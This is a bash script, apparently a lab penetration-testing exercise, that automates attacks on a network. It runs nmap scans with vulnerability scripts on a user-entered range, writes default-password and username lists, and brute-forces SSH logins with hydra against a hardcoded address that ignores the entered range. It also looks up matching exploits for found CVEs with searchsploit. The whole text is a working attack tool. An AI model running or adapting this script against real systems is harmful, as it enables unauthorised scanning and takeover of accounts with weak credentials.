                                                                                
#!/bin/bash

echo "welcome to the vulner network scanner"

read -p "enter the network range to scan : " network
read -p "enter a name for output folder: " folder

mkdir -p "$folder"

echo "choose scan type:"
echo "1) basic"
echo "2) full"
read -p "your choice (1 or 2): " scan_level

if [[ ! $network =~ ^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+/[0-9]+$ ]]; then
    echo "bad network format"
    exit 1
fi

if [[ "$scan_level" != "1" && "$scan_level" != "2" ]]; then
    echo "rong  option exiting"
    exit 1
fi

echo "[*] starting nmap"
if [ "$scan_level" == "1" ]; then
    nmap -sS -sU -sV "$network" -oN "$folder/basic_scan.txt"
else
    nmap -sS -sU -sV --script vuln "$network" -oN "$folder/full_scan.txt"
fi

echo "[*] trying weak ssh paswords"

pss="$folder/passwords.lst"
echo -e "123456\nadmin\n1234\nroot\npassword" > "$pss"

user_file="$folder/users.lst"
echo -e "admin\nuser\nroot" > "$user_file"

hydra -L "$user_file" -P "$pss" ssh://10.0.2.15 -o "$folder/hydra_results.txt"

if [ "$scan_level" == "2" ]; then
    echo "[*] finding cves in the scan"
    grep -oE "CVE-[0-9]{4}-[0-9]{4,}" "$folder/full_scan.txt" | sort -u > "$folder/cves.txt"


    while read cve; do
        searchsploit "$cve" >> "$folder/searchsploit.txt"
    done < "$folder/cves.txt"
fi

echo "[*] making zip file"
zip -r "$folder.zip" "$folder"

read -p "do you want to search in the results? y\n: " search
if [[ "$search" == "y" ]]; then
    read -p "keyword to search: " word
    grep -rni "$word" "$folder"
fi

echo " all done chek folder "

